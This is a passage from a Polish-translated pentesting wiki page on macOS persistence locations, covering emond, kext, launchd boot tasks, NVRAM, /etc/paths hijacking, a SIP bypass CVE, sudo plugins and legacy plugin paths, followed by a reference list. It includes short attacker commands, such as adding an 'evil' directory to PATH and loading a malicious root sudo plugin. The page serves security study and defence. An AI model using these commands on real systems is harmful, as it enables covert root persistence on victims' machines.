Opracowanie: [https://theevilbit.github.io/beyond/beyond_0023/](https://theevilbit.github.io/beyond/beyond_0023/)<sup>[[34]](#references)</sup>

Wprowadzony przez Apple mechanizm **emond** służy do rejestrowania zdarzeń. Wygląda na niedopracowany lub być może porzucony, ale nadal jest dostępny. Choć usługa ta nie jest szczególnie przydatna administratorom komputerów Mac, ten mało znany mechanizm może posłużyć aktorom stanowiącym zagrożenie jako subtelna metoda utrzymania dostępu, prawdopodobnie niezauważona przez większość administratorów systemu macOS.<sup>[[34]](#references)</sup>

Osobom, które wiedzą o jego istnieniu, łatwo jest wykryć wszelkie złośliwe wykorzystanie **emond** . Systemowy LaunchDaemon tej usługi wyszukuje skrypty do uruchomienia w jednym katalogu. Można to sprawdzić za pomocą następującego polecenia:

```bash
ls -l /private/var/db/emondClients
```

### ~~XQuartz~~

Opracowanie: [https://theevilbit.github.io/beyond/beyond_0018/](https://theevilbit.github.io/beyond/beyond_0018/)<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="location-37"></span>Lokalizacja

- **`/opt/X11/etc/X11/xinit/privileged_startx.d`**
  - Wymagane uprawnienia administratora
  - **Wyzwalacz**: z XQuartz

#### <span class="translation-source-anchor" id="description--exploit-6"></span>Opis i wykorzystanie

XQuartz **nie jest już instalowany w systemie macOS**, dlatego więcej informacji znajdziesz w opracowaniu.<sup>[[3]](#references)</sup>

### ~~kext~~

> [!CAUTION]
> Instalacja kext jest tak skomplikowana, nawet z uprawnieniami administratora, że nie uważa się jej za praktyczną metodę ucieczki z piaskownicy ani utrzymania dostępu, chyba że dysponujesz exploitem.

#### <span class="translation-source-anchor" id="location-38"></span>Lokalizacja

Aby zainstalować KEXT jako element startowy, należy go **zainstalować w jednej z następujących lokalizacji**:

- `/System/Library/Extensions`
  - Pliki KEXT wbudowane w system operacyjny OS X.
- `/Library/Extensions`
  - Pliki KEXT instalowane przez oprogramowanie innych firm

Aktualnie załadowane pliki kext można wyświetlić za pomocą:

```bash
kextstat #List loaded kext
kextload /path/to/kext.kext #Load a new one based on path
kextload -b com.apple.driver.ExampleBundle #Load a new one based on path
kextunload /path/to/kext.kext
kextunload -b com.apple.driver.ExampleBundle
```

Więcej informacji o [**rozszerzeniach jądra znajdziesz w tej sekcji**](macos-security-and-privilege-escalation/mac-os-architecture/index.html#i-o-kit-drivers).

### ~~amstoold~~

Opis: [https://theevilbit.github.io/beyond/beyond_0029/](https://theevilbit.github.io/beyond/beyond_0029/)<sup>[[35]](#references)</sup>

#### <span class="translation-source-anchor" id="location-39"></span>Lokalizacja

- **`/usr/local/bin/amstoold`**
  - Wymagane uprawnienia roota

#### <span class="translation-source-anchor" id="description--exploitation-26"></span>Opis i wykorzystanie

Najwyraźniej plik `plist` z lokalizacji `/System/Library/LaunchAgents/com.apple.amstoold.plist` używał tego pliku binarnego, udostępniając jednocześnie usługę XPC... Rzecz w tym, że plik binarny nie istniał, więc można było umieścić tam własny plik, a gdy wywołano usługę XPC, uruchamiany był właśnie ten plik.<sup>[[35]](#references)</sup>

Nie mogę już znaleźć tego w moim systemie macOS.

### ~~xsanctl~~

Opis: [https://theevilbit.github.io/beyond/beyond_0015/](https://theevilbit.github.io/beyond/beyond_0015/)<sup>[[36]](#references)</sup>

#### <span class="translation-source-anchor" id="location-40"></span>Lokalizacja

- **`/Library/Preferences/Xsan/.xsanrc`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz**: uruchomienie usługi (rzadko)

#### <span class="translation-source-anchor" id="description--exploit-7"></span>Opis i wykorzystanie

Najwyraźniej ten skrypt jest uruchamiany bardzo rzadko; nie udało mi się go nawet znaleźć w moim systemie macOS, więc jeśli chcesz dowiedzieć się więcej, zajrzyj do opisu.<sup>[[36]](#references)</sup>

### ~~/etc/rc.common~~

> [!CAUTION] > **To nie działa w nowoczesnych wersjach macOS**

Można też umieścić tutaj **polecenia, które zostaną wykonane podczas uruchamiania systemu.** Przykład zwykłego skryptu rc.common:

```bash
#
# Common setup for startup scripts.
#
# Copyright 1998-2002 Apple Computer, Inc.
#

######################
# Configure the shell #
######################

#
# Be strict
#
#set -e
set -u

#
# Set command search path
#
PATH=/bin:/sbin:/usr/bin:/usr/sbin:/usr/libexec:/System/Library/CoreServices; export PATH

#
# Set the terminal mode
#
#if [ -x /usr/bin/tset ] && [ -f /usr/share/misc/termcap ]; then
#    TERM=$(tset - -Q); export TERM
#fi

###################
# Useful functions #
###################

#
# Determine if the network is up by looking for any non-loopback
# internet network interfaces.
#
CheckForNetwork()
{
    local test

    if [ -z "${NETWORKUP:=}" ]; then
	test=$(ifconfig -a inet 2>/dev/null | sed -n -e '/127.0.0.1/d' -e '/0.0.0.0/d' -e '/inet/p' | wc -l)
	if [ "${test}" -gt 0 ]; then
	    NETWORKUP="-YES-"
	else
	    NETWORKUP="-NO-"
	fi
    fi
}

alias ConsoleMessage=echo

#
# Process management
#
GetPID ()
{
    local program="$1"
    local pidfile="${PIDFILE:=/var/run/${program}.pid}"
    local     pid=""

    if [ -f "${pidfile}" ]; then
	pid=$(head -1 "${pidfile}")
	if ! kill -0 "${pid}" 2> /dev/null; then
	    echo "Bad pid file $pidfile; deleting."
	    pid=""
	    rm -f "${pidfile}"
	fi
    fi

    if [ -n "${pid}" ]; then
	echo "${pid}"
	return 0
    else
	return 1
    fi
}

#
# Generic action handler
#
RunService ()
{
    case $1 in
      start  ) StartService   ;;
      stop   ) StopService    ;;
      restart) RestartService ;;
      *      ) echo "$0: unknown argument: $1";;
    esac
}
```

### <span class="translation-source-anchor" id="launchd-boot-tasks"></span>Zadania rozruchowe launchd

Opis: [https://theevilbit.github.io/beyond/beyond_0034/](https://theevilbit.github.io/beyond/beyond_0034/)<sup>[[40]](#references)</sup>

- Przydatne do obejścia piaskownicy: [🔴](https://emojipedia.org/large-red-circle) (wymagane uprawnienia roota)
- Wymagane uprawnienia roota, a ponadto obejście **SIP** lub uprawnienie **`kTCCServiceSystemPolicySysAdminFiles`**/Pełny dostęp do dysku — zależnie od ścieżki

#### <span class="translation-source-anchor" id="location-41"></span>Lokalizacja

`launchd` zawiera wbudowany plik plist w sekcji **`__TEXT,__config`** , opisujący wczesne „zadania rozruchowe”. Wskazuje on kilka skryptów/plików binarnych, które domyślnie **nie** istnieją i mogą zostać utworzone przez atakującego:

- Zestaw omijający SIP: **`/Library/Apple/usr/libexec/finish_demo_restore`**, **`/private/var/install/shutdown_installer_tasks`**, **`/private/var/install/deferred_install`**
- Zestaw TCC/FDA: **`/etc/rc.server`**, **`/etc/rc.cdrom`**, **`/etc/rc.netboot`** (`rc.netboot` występuje fabrycznie dopiero w systemie Sequoia lub nowszym)

#### <span class="translation-source-anchor" id="description--exploitation-27"></span>Opis i wykorzystanie

Zrzut wbudowanej tabeli zadań pozwala sprawdzić, które pliki uruchomi `launchd` i które klucze są obsługiwane (`Program`, `ProgramArguments`, `PerformAfterUserspaceReboot`, `RequireSuccess`…):

```bash
otool -X -s __TEXT __config /sbin/launchd | awk '{print $2 $3 $4 $5}' | \
  xxd -r -p | hexdump -v -e '1/4 "%08x"' -e '"\n"' | xxd -r -p
```

Utworzenie jednego z plików, do których odwołuje się tabela (np. `/etc/rc.server`), sprawi, że `launchd` uruchomi go przy następnym ponownym rozruchu (w przestrzeni użytkownika). Najbardziej przydatne wpisy są blokowane przez SIP lub wymagają uprawnień TCC SysAdminFiles/Full Disk Access, więc jest to technika wymagająca uprawnień roota i uruchamiana podczas ponownego rozruchu.<sup>[[40]](#references)</sup>

### ~~NVRAM (`apple-trusted-trampoline`)~~

Opis: [https://theevilbit.github.io/beyond/beyond_0035/](https://theevilbit.github.io/beyond/beyond_0035/)<sup>[[41]](#references)</sup>

Zadanie rozruchowe `rc.trampoline` podczas uruchamiania uruchamia **binarny plik platformowy (podpisany przez Apple)** zapisany w zmiennej NVRAM `apple-trusted-trampoline`, ale **tylko wtedy, gdy ustawiono argument rozruchowy `rc.trampoline=1`, a SIP jest wyłączony** (obowiązuje limit rozmiaru ok. 390&nbsp;KB oraz wymóg blokującego działania/szybkiego powrotu). Ponieważ wymaga **uprawnień roota, wyłączonego SIP i ładunku podpisanego przez Apple**, w praktyce nie nadaje się do utrwalania dostępu i została tu wymieniona jedynie dla kompletności.<sup>[[41]](#references)</sup>

### <span class="translation-source-anchor" id="etcpaths-and-etcpathsd-path-hijack"></span>/etc/paths i /etc/paths.d (przejęcie PATH)

- Przydatne do obejścia piaskownicy: [🔴](https://emojipedia.org/large-red-circle) (wymagany root do zapisu)
- Wymagany root

#### <span class="translation-source-anchor" id="location-42"></span>Lokalizacja

- **`/etc/paths`** i **`/etc/paths.d/*`** — odczytywane przez **`path_helper`** (wywoływany z `/etc/zprofile`) w celu utworzenia domyślnej wartości `PATH` podczas logowania.

#### <span class="translation-source-anchor" id="description--exploitation-28"></span>Opis i wykorzystanie

Oba pliki należą do roota. Dodanie katalogu kontrolowanego przez atakującego na początku listy (przez edycję `/etc/paths` lub umieszczenie pliku w `/etc/paths.d/`) sprawia, że katalog ten pojawia się wysoko w zmiennej `PATH` każdej nowej powłoki logowania, więc złośliwy plik binarny o nazwie popularnego polecenia (`ls`, `git`, …) **przesłania** prawdziwy plik i uruchamia się, gdy ofiara następnym razem wywoła to polecenie.

```bash
# e.g. Homebrew already ships a /etc/paths.d entry; an attacker drops their own
echo "/private/tmp/evil" | sudo tee /etc/paths.d/00-evil
# -> /private/tmp/evil is prepended to PATH for new login shells
```

### <span class="translation-source-anchor" id="storagekitd-sip-bypass-cve-2024-44243"></span>Obejście SIP przez storagekitd (CVE-2024-44243)

Opis: [https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)<sup>[[46]](#references)</sup>

- Przydatne do obejścia piaskownicy: [🔴](https://emojipedia.org/large-red-circle) (wymagany root)
- Wymagany root; rezultat **obchodzi SIP**. Dotyczy systemów macOS **15.0–15.1**, naprawiono w **15.2**

#### <span class="translation-source-anchor" id="location-43"></span>Lokalizacja

- Umieść pakiet systemu plików w **`/Library/Filesystems/`**.

#### <span class="translation-source-anchor" id="description--exploitation-29"></span>Opis i wykorzystanie

`storagekitd` ma uprawnienie **`com.apple.rootless.install.heritable`** i uruchamiał pliki binarne pakietów systemów plików z dziedziczoną możliwością **omijania** SIP. Umieszczając złośliwy pakiet systemu plików, atakujący mógł uruchomić kod z możliwością obejścia SIP, aby zainstalować **trwałe rozszerzenia jądra** lub zapisywać w chronionych przez SIP katalogach `LaunchDaemon` — trwałość, która przetrwa zwykłe zabezpieczenia i je pokona.<sup>[[46]](#references)</sup> Apple naprawiło ten problem w macOS Sequoia 15.2.

### <span class="translation-source-anchor" id="sudo-plugins-etcsudoconf"></span>wtyczki sudo (/etc/sudo.conf)

Opis: [Tworzenie wtyczek Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)<sup>[[51]](#references)</sup>

- Przydatne do omijania piaskownicy: [🔴](https://emojipedia.org/large-red-circle) (wymaga uprawnień roota do zapisu w `/etc/sudo.conf`)
- Instalacja wymaga uprawnień roota; następnie wtyczka uruchamia się przy **każdym wywołaniu `sudo`** (w kontekście setuid-root)

#### <span class="translation-source-anchor" id="location-44"></span>Lokalizacja

- **`/etc/sudo.conf`** — wiersze `Plugin` ładują obiekty współdzielone z **`/usr/libexec/sudo/`** (lub ze ścieżki bezwzględnej). Domyślnie plik nie istnieje (sudo używa wbudowanej polityki), więc jego utworzenie stanowi czysty punkt zaczepienia.

#### <span class="translation-source-anchor" id="description--exploitation-30"></span>Opis i wykorzystanie

`sudo` ładuje wtyczki polityki, zatwierdzania i audytu z `/etc/sudo.conf`. Ponieważ `sudo` ma ustawiony setuid-root, złośliwa wtyczka w postaci obiektu współdzielonego jest wykonywana z **uprawnieniami roota za każdym razem, gdy dowolny użytkownik uruchamia `sudo`** — zapewnia trwały dostęp roota i wgląd w każde polecenie sudo.<sup>[[51]](#references)</sup> macOS dostarczany jest z sudo 1.9.x, które obsługuje API wtyczek.

```bash
# As root: load a malicious audit/approval plugin on every sudo
cat > /etc/sudo.conf <<'CONF'
Plugin sudoers_policy sudoers.so
Plugin ht_audit /usr/libexec/sudo/ht_audit.so
CONF
# ht_audit.so's constructor / audit_open runs as root on the next `sudo <anything>`
```

### <span class="translation-source-anchor" id="coremediaio-dal-plug-ins"></span>Wtyczki CoreMediaIO DAL

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>\
Minimalny przykład: [https://github.com/johnboiles/coremediaio-dal-minimal-example](https://github.com/johnboiles/coremediaio-dal-minimal-example)<sup>[[54]](#references)</sup>

- **Przestarzały mechanizm:** wycofany od macOS 12.3. macOS 14.1 i nowsze domyślnie wyłączają przestarzałe wtyczki wideo. Zanim ta metoda zadziała, użytkownik musi przywrócić obsługę starszych wtyczek wideo z poziomu trybu odzyskiwania; samo istnienie katalogu z prawem zapisu nie wystarczy. [Aktualne zalecenia pomocy technicznej Apple](https://support.apple.com/en-us/108387).
- Zapis do katalogu wtyczek wymaga uprawnień roota. Wykonanie kodu zależy od zgodnego klienta, który nadal ładuje wtyczki DAL; nie testowano tego w czasie działania systemu macOS 26.

#### <span class="translation-source-anchor" id="location-45"></span>Lokalizacja

- **`/Library/CoreMediaIO/Plug-Ins/DAL/*.plugin`**
  - Wymagane uprawnienia roota
  - **Wyzwalacz:** Zgodny klient kamery wykrywa urządzenia **po przywróceniu obsługi starszych wtyczek**. Weryfikacja biblioteki klienta może zablokować wtyczkę innej firmy.

#### <span class="translation-source-anchor" id="description--exploitation-31"></span>Opis i wykorzystanie

Wtyczki CoreMediaIO **DAL** (warstwy abstrakcji urządzeń) były ładowane we własnym procesie przez niektóre aplikacje do obsługi kamer. Prezentacja [rozszerzeń aparatu](https://developer.apple.com/videos/play/wwdc2022/10022/) firmy Apple wyraźnie stwierdza, że starsze wtyczki DAL **nie** działały z FaceTime, QuickTime Player ani Photo Booth, a wielu innych klientów wymaga poprawnej walidacji bibliotek. Nowoczesne [rozszerzenia Core Media I/O](https://developer.apple.com/documentation/coremediaio) działają poza procesem, z odrębnym modelem instalacji i zatwierdzania. Historyczna technika działająca wewnątrz procesu nie oznacza ogólnego obejścia TCC aparatu w obecnym systemie macOS.<sup>[[53]](#references)[[54]](#references)</sup>

Obserwacja w trybie tylko do odczytu w macOS 26: `/Library/CoreMediaIO/Plug-Ins/DAL` istnieje i jest własnością użytkownika root. Nie zweryfikowano ani obsługi starszych wtyczek, ani ich ładowania przez jakiegokolwiek klienta.

### <span class="translation-source-anchor" id="directory-service-plugins"></span>Wtyczki Directory Service

Opis: [https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)<sup>[[53]](#references)</sup>

- **Starszy mechanizm, działający warunkowo:** Wymaga instalacji przez użytkownika root oraz wtyczki, która jest faktycznie skonfigurowana i załadowana. API wtyczek DirectoryService jest przestarzałe; przed uznaniem tego za mechanizm uruchamiany podczas rozruchu sprawdź konfigurację Open Directory na docelowym Macu.

#### <span class="translation-source-anchor" id="location-46"></span>Lokalizacja

- **`/Library/DirectoryServices/PlugIns/*.dsplug`**
  - Wymagane uprawnienia użytkownika root
  - **Wyzwalacz:** `dspluginhelperd` ładuje kwalifikującą się, skonfigurowaną wtyczkę, gdy wymaga tego Open Directory. [Przewodnik Apple dotyczący środowiska uruchomieniowego wtyczek](https://developer.apple.com/library/archive/documentation/Networking/Conceptual/Open_Dir_Plugin/RuntimeEnviornment/RuntimeEnviornment.html) podaje, że wtyczki nieskonfigurowane do uruchamiania podczas startu mogą być ładowane na żądanie po otwarciu ich węzła.

#### <span class="translation-source-anchor" id="description--exploitation-32"></span>Opis i wykorzystanie

`dspluginhelperd` obsługuje starsze pakiety wtyczek DirectoryService. Złośliwa wtyczka może stanowić ścieżkę uprzywilejowanego wykonywania kodu, jeśli starsza wtyczka zostanie zaakceptowana i aktywowana; jest to mechanizm odrębny od PAM i wtyczek autoryzacyjnych. Sama obecność katalogu nie dowodzi, że nowo napisana wtyczka zostanie uruchomiona przy następnym rozruchu. Lokalne podręczniki Apple `dspluginhelperd(8)` i `opendirectoryd(8)` w macOS 26.5 nadal wymieniają ten program pomocniczy i tę starszą ścieżkę.<sup>[[53]](#references)</sup>

Obserwacja w trybie tylko do odczytu w macOS 26: `/Library/DirectoryServices/PlugIns` i `/usr/libexec/dspluginhelperd` istnieją. Podczas tego testu nie zainstalowano, nie skonfigurowano ani nie załadowano żadnej wtyczki.

## <span class="translation-source-anchor" id="persistence-techniques-and-tools"></span>Techniki i narzędzia utrzymywania dostępu

- [https://github.com/cedowens/Persistent-Swift](https://github.com/cedowens/Persistent-Swift)
- [https://github.com/D00MFist/PersistentJXA](https://github.com/D00MFist/PersistentJXA)

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [2025 — rok infostealerów](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [Poza dobrymi, starymi LaunchAgents — 1 — pliki startowe powłoki](https://theevilbit.github.io/beyond/beyond_0001/)
- [3] [Poza dobrymi, starymi LaunchAgents — 18 — X11 i XQuartz](https://theevilbit.github.io/beyond/beyond_0018/)
- [4] [Poza dobrymi, starymi LaunchAgents — 21 — ponownie otwierane aplikacje](https://theevilbit.github.io/beyond/beyond_0021/)
- [5] [Poza dobrymi, starymi LaunchAgents — 20 — preferencje Terminala](https://theevilbit.github.io/beyond/beyond_0020/)
- [6] [Poza dobrymi, starymi LaunchAgents — 13 — wtyczki audio](https://theevilbit.github.io/beyond/beyond_0013/)
- [7] [Wtyczki Audio Unit (SpecterOps)](https://posts.specterops.io/audio-unit-plug-ins-896d3434a882)
- [8] [Poza dobrymi, starymi LaunchAgents — 12 — wtyczki QuickLook](https://theevilbit.github.io/beyond/beyond_0012/)
- [9] [Poza dobrymi, starymi LaunchAgents — 22 — LoginHook i LogoutHook](https://theevilbit.github.io/beyond/beyond_0022/)
- [10] [Poza dobrymi, starymi LaunchAgents — 4 — zadania cron](https://theevilbit.github.io/beyond/beyond_0004/)
- [11] [Poza dobrymi, starymi LaunchAgents — 2 — uruchamianie iTerm2](https://theevilbit.github.io/beyond/beyond_0002/)
- [12] [Poza dobrymi, starymi LaunchAgents — 7 — wtyczki xbar](https://theevilbit.github.io/beyond/beyond_0007/)
- [13] [Poza dobrymi, starymi LaunchAgents — 8 — Hammerspoon](https://theevilbit.github.io/beyond/beyond_0008/)
- [14] [Poza dobrymi, starymi LaunchAgents — 6 — SSHRC](https://theevilbit.github.io/beyond/beyond_0006/)
- [15] [Poza dobrymi, starymi LaunchAgents — 3 — elementy logowania](https://theevilbit.github.io/beyond/beyond_0003/)
- [16] [Poza dobrymi, starymi LaunchAgents — 14 — atrun](https://theevilbit.github.io/beyond/beyond_0014/)
- [17] [Poza dobrymi, starymi LaunchAgents — 24 — akcje folderów](https://theevilbit.github.io/beyond/beyond_0024/)
- [18] [Akcje folderów zapewniające trwałość w systemie macOS (SpecterOps)](https://posts.specterops.io/folder-actions-for-persistence-on-macos-8923f222343d)
- [19] [Poza dobrymi, starymi LaunchAgents — 27 — skróty w Docku](https://theevilbit.github.io/beyond/beyond_0027/)
- [20] [Poza dobrymi, starymi LaunchAgents — 17 — selektory kolorów](https://theevilbit.github.io/beyond/beyond_0017/)
- [21] [Poza dobrymi, starymi LaunchAgents — 26 — wtyczki Finder Sync](https://theevilbit.github.io/beyond/beyond_0026/)
- [22] [Analiza mechanizmu utrwalania „Mac File Opener” (Objective-See)](https://objective-see.org/blog/blog_0x11.html)
- [23] [Poza dobrymi, starymi LaunchAgents — 16 — wygaszacz ekranu](https://theevilbit.github.io/beyond/beyond_0016/)
- [24] [Zachowaj dostęp: wygaszacze ekranu jako mechanizm utrwalania w macOS (SpecterOps)](https://posts.specterops.io/saving-your-access-d562bf5bf90b)
- [25] [Poza dobrymi, starymi LaunchAgents — 11 — importery Spotlight](https://theevilbit.github.io/beyond/beyond_0011/)
- [26] [Poza dobrymi, starymi LaunchAgents — 9 — panel ustawień](https://theevilbit.github.io/beyond/beyond_0009/)
- [27] [Poza dobrymi, starymi LaunchAgents — 19 — skrypty okresowe](https://theevilbit.github.io/beyond/beyond_0019/)
- [28] [Poza dobrymi, starymi LaunchAgents — 5 — moduły uwierzytelniania wymiennego (PAM)](https://theevilbit.github.io/beyond/beyond_0005/)
- [29] [Poza dobrymi, starymi LaunchAgents — 28 — wtyczki autoryzacji](https://theevilbit.github.io/beyond/beyond_0028/)
- [30] [Kradzież danych uwierzytelniających z użyciem wtyczek autoryzacji (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Poza dobrymi, starymi LaunchAgents — 30 — plik konfiguracyjny man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Poza dobrymi, starymi LaunchAgents — 25 — moduły Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Poza dobrymi, starymi LaunchAgents — 31 — framework audytu BSM](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Poza dobrymi, starymi LaunchAgents — 23 — emond, demon monitorujący zdarzenia](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Poza dobrymi, starymi LaunchAgents — 29 — amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Poza dobrymi, starymi LaunchAgents — 15 — xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Poza dobrymi, starymi LaunchAgents — 10 — pliki skryptów aplikacji](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Poza dobrymi, starymi LaunchAgents — 32 — wtyczki kafelków Docka](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Poza dobrymi, starymi LaunchAgents — 33 — widżety](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Poza dobrymi, starymi LaunchAgents — 34 — zadania rozruchowe launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Poza dobrymi, starymi LaunchAgents — 35 — utrzymywanie trwałości przez NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Wykorzystanie poczty e-mail do utrzymania trwałości w OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Podejrzana modyfikacja plist reguł Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Złośliwe profile — jedno z najpoważniejszych zagrożeń dla komputerów Mac (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Sztuka złośliwego oprogramowania na Maca, tom 1 — rozdz. 0x2: utrzymywanie trwałości (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Analiza CVE-2024-44243, obejścia SIP w macOS za pomocą rozszerzeń jądra (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Zdalne wykonanie kodu i eksfiltracja tokenów API za pośrednictwem plików projektu Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nowa luka w GitHub Copilot i Cursor — backdoor w pliku reguł (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome — alternatywne metody instalacji (rozszerzenia zewnętrzne)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Usuń ExtensionInstallForcelist w Chrome na Macu (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [O tworzeniu wtyczek Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Zdalne wykorzystywanie Maca za pomocą niestandardowych schematów URL (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Dwie sztuczki utrzymywania trwałości w macOS wykorzystujące wtyczki (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Minimalny przykład CoreMediaIO DAL (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: analiza podatności macOS TCC opartej na Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Dokumentacja modułu Python `site` (pliki .pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Od Spotlight do Apple Intelligence — wykorzystanie podatności 0day do kradzieży danych, które zasilają sztuczną inteligencję macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — pliki konfiguracji uruchamiania pakietów](https://peps.python.org/pep-0829/)
- [59] [Dokumentacja Python 3.15 `site` — punkty wejścia podczas uruchamiania](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 i pliki `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
